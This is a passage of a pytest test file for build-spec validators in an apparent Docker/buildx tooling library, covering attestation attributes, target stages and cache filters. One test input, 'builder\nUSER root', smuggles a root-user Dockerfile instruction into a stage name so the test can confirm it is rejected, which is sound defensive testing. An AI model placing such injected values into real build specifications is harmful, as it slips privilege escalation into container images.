        pytest.param("mode=max,MODE=min", "duplicate attribute", id="duplicate-key-case"),
        pytest.param("type=provenance", "cannot set the 'type'", id="type-attribute"),
        pytest.param(
            '"type=provenance",mode=max', "cannot set the 'type'", id="quoted-type-attribute"
        ),
        pytest.param("TYPE=provenance", "cannot set the 'type'", id="type-attribute-case"),
        pytest.param("disabled=true", "cannot set the 'disabled'", id="disabled-attribute"),
        pytest.param(
            "mode=max,disabled=false", "cannot set the 'disabled'", id="disabled-attribute-after"
        ),
    ],
)
def test_buildx_attestation_rejects_shapes_buildx_cannot_carry(value: object, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_buildx_attestation(value, field="provenance")


def test_buildx_attestation_errors_never_echo_a_value() -> None:
    secret = "s3cr3t-attestation-value"
    values = [
        f"mode={secret},mode={secret}",
        f"mode=max\ud800{secret}",
        f" {secret}=max",
        f"mode={secret}\n",
    ]

    for value in values:
        with pytest.raises(SpecValidationError) as exc_info:
            validate_buildx_attestation(value, field="sbom")

        assert secret not in str(exc_info.value)


@pytest.mark.parametrize(
    ("provenance", "sbom"),
    [
        pytest.param(False, None, id="provenance-disabled"),
        pytest.param(False, False, id="both-disabled"),
    ],
)
def test_single_manifest_accepts_explicitly_disabled_attestations(
    provenance: bool, sbom: bool | None
) -> None:
    require_single_manifest_attestations(oci_mediatypes=False, provenance=provenance, sbom=sbom)


@pytest.mark.parametrize("oci_mediatypes", [None, True])
def test_single_manifest_guard_is_inert_without_a_single_manifest_request(
    oci_mediatypes: bool | None,
) -> None:
    require_single_manifest_attestations(
        oci_mediatypes=oci_mediatypes, provenance="mode=max", sbom=True
    )


@pytest.mark.parametrize(
    ("provenance", "sbom"),
    [
        pytest.param(None, None, id="provenance-unset"),
        pytest.param(True, None, id="provenance-enabled"),
        pytest.param("mode=max", None, id="provenance-attributes"),
        pytest.param("false", None, id="provenance-string-false"),
        pytest.param(False, True, id="sbom-enabled"),
        pytest.param(False, "mode=max", id="sbom-attributes"),
        pytest.param(False, "false", id="sbom-string-false"),
    ],
)
def test_single_manifest_requires_attestations_to_be_explicitly_disabled(
    provenance: bool | str | None, sbom: bool | str | None
) -> None:
    with pytest.raises(
        SpecValidationError, match=r"BuildKitBackend\(provenance=False, sbom=False\)"
    ):
        require_single_manifest_attestations(oci_mediatypes=False, provenance=provenance, sbom=sbom)


_AVAILABLE_STAGES = {"base": "base", "builder": "Builder", "runtime": "runtime"}


class TestTargetStageSelection:
    def test_none_selects_no_stage(self) -> None:
        assert validate_target_stage(None, available=_AVAILABLE_STAGES) is None

    @pytest.mark.parametrize(
        "value",
        [
            pytest.param("builder", id="lowercase"),
            pytest.param("BUILDER", id="uppercase"),
            pytest.param("BuIlDeR", id="mixed-case"),
            pytest.param("base", id="transitive-base-stage"),
        ],
    )
    def test_canonicalizes_any_casing_to_the_declared_spelling(self, value: str) -> None:
        expected = _AVAILABLE_STAGES[value.lower()]

        assert validate_target_stage(value, available=_AVAILABLE_STAGES) == expected

    def test_unknown_stage_error_lists_the_available_stages(self) -> None:
        with pytest.raises(
            SpecValidationError,
            match="Unknown target_stage 'missing'; available stages: base, Builder, runtime",
        ):
            validate_target_stage("missing", available=_AVAILABLE_STAGES)

    def test_unknown_stage_error_notes_a_spec_with_no_named_stages(self) -> None:
        with pytest.raises(SpecValidationError, match="defines no named stages"):
            validate_target_stage("builder", available={})

    @pytest.mark.parametrize(
        ("value", "match"),
        [
            pytest.param("1builder", "Invalid target_stage", id="leading-digit"),
            pytest.param("builder user", "Invalid target_stage", id="space"),
            pytest.param("builder\nUSER root", "Invalid target_stage", id="newline-injection"),
            pytest.param("", "target_stage cannot be empty", id="empty"),
            pytest.param(123, "target_stage must be a str", id="non-str"),
        ],
    )
    def test_rejects_names_outside_the_stage_grammar(self, value: object, match: str) -> None:
        with pytest.raises(SpecValidationError, match=match):
            validate_target_stage(value, available=_AVAILABLE_STAGES)

    def test_syntax_only_check_accepts_a_stage_the_caller_owns(self) -> None:
        # Direct target and backend calls have no ImageSpec to resolve a stage
        # universe from, so an unknown-but-well-formed name passes through.
        assert validate_target_stage("future-stage", available=None) == "future-stage"

    def test_syntax_only_check_still_rejects_injection(self) -> None:
        with pytest.raises(SpecValidationError, match="Invalid target_stage"):
            validate_target_stage("builder\nUSER root", available=None)


class TestNoCacheFilterValidation:
    @pytest.mark.parametrize(
        "shape",
        [
            pytest.param(None, id="none"),
            pytest.param("builder", id="str"),
            *rejected_sequence_shapes(),
            pytest.param(42, id="int"),
        ],
    )
    def test_rejects_wrong_container_shapes_with_type_errors(self, shape: object) -> None:
        with pytest.raises(TypeError, match="no_cache_filter must be a sequence of stage names"):
            validate_no_cache_filter(shape)

    @pytest.mark.parametrize(
        ("entry", "match"),
        [
            pytest.param(1, "no_cache_filter stage must be a str", id="int"),
            pytest.param(None, "no_cache_filter stage must be a str", id="none"),
            pytest.param(b"builder", "no_cache_filter stage must be a str", id="bytes"),
            pytest.param("1builder", "Invalid no_cache_filter stage", id="leading-digit"),
            pytest.param("builder user", "Invalid no_cache_filter stage", id="space"),
            pytest.param("", "no_cache_filter stage cannot be empty", id="empty"),
        ],
    )
    def test_rejects_invalid_stage_elements(self, entry: object, match: str) -> None:
        with pytest.raises(SpecValidationError, match=match):
            validate_no_cache_filter((entry,))

    def test_returns_a_tuple_for_any_sequence(self) -> None:
        assert validate_no_cache_filter(["builder"]) == ("builder",)

    def test_preserves_first_seen_order_without_sorting(self) -> None:
        assert validate_no_cache_filter(("runtime", "base", "builder")) == (
            "runtime",
            "base",
            "builder",
        )

    def test_deduplicates_case_insensitively_keeping_the_first_spelling(self) -> None:
        assert validate_no_cache_filter(["Builder", "builder", "BUILDER", "runtime"]) == (
            "Builder",
            "runtime",
        )

    def test_canonicalizes_to_the_declared_spelling_with_a_spec(self) -> None:
        assert validate_no_cache_filter(
            ("Runtime", "BUILDER", "builder"), available=_AVAILABLE_STAGES
        ) == ("runtime", "Builder")

    def test_rejects_unknown_stages_when_the_spec_is_known(self) -> None:
        with pytest.raises(
            SpecValidationError,
            match="Unknown no_cache_filter stage 'missing'",
        ):
            validate_no_cache_filter(("missing",), available=_AVAILABLE_STAGES)

    def test_rejects_any_stage_when_the_spec_has_no_named_stages(self) -> None:
        with pytest.raises(SpecValidationError, match="defines no named stages"):
            validate_no_cache_filter(("builder",), available={})

    def test_checks_syntax_only_when_no_spec_is_available(self) -> None:
        assert validate_no_cache_filter(("future-stage",)) == ("future-stage",)


class TestBuildCacheControlsValidation:
    def test_validates_target_stage_and_filter_together(self) -> None:
        assert validate_build_cache_controls(
            target_stage="RUNTIME",
            no_cache=False,
            no_cache_filter=("BUILDER",),
            available=_AVAILABLE_STAGES,
        ) == ("runtime", False, ("Builder",))

    def test_defaults_select_no_stage_and_bypass_no_cache(self) -> None:
        assert validate_build_cache_controls(
            target_stage=None,
            no_cache=False,
            no_cache_filter=(),
            available={},
        ) == (None, False, ())

    def test_allows_a_full_rebuild_without_a_stage_filter(self) -> None:
        assert validate_build_cache_controls(
            target_stage=None,
            no_cache=True,
            no_cache_filter=(),
            available=_AVAILABLE_STAGES,
        ) == (None, True, ())

    def test_propagates_wrong_filter_shapes_as_type_errors(self) -> None:
        with pytest.raises(TypeError, match="no_cache_filter must be a sequence"):
            validate_build_cache_controls(
                target_stage=None,
                no_cache=False,
                no_cache_filter=None,
                available=_AVAILABLE_STAGES,
            )

    def test_rejects_a_non_bool_no_cache(self) -> None:
        with pytest.raises(SpecValidationError, match="no_cache must be a bool"):
            validate_build_cache_controls(
                target_stage=None,
                no_cache=1,
                no_cache_filter=(),
                available=_AVAILABLE_STAGES,
            )

    def test_rejects_no_cache_combined_with_a_stage_filter(self) -> None:
        with pytest.raises(
            SpecValidationError, match="no_cache=True cannot be combined with no_cache_filter"
        ):
            validate_build_cache_controls(
                target_stage=None,
                no_cache=True,
                no_cache_filter=("builder",),
                available=_AVAILABLE_STAGES,
            )

    def test_rejects_an_unknown_target_stage(self) -> None:
        with pytest.raises(SpecValidationError, match="Unknown target_stage 'missing'"):
            validate_build_cache_controls(
                target_stage="missing",
                no_cache=False,
                no_cache_filter=(),
                available=_AVAILABLE_STAGES,
            )

    def test_syntax_only_check_skips_stage_existence_but_keeps_the_rules(self) -> None:
        assert validate_build_cache_controls(
            target_stage="future-stage",
            no_cache=False,
            no_cache_filter=("other-stage", "OTHER-STAGE"),
            available=None,
        ) == ("future-stage", False, ("other-stage",))

        with pytest.raises(SpecValidationError, match="no_cache=True cannot be combined"):
            validate_build_cache_controls(
                target_stage=None,
                no_cache=True,
                no_cache_filter=("builder",),
                available=None,
            )
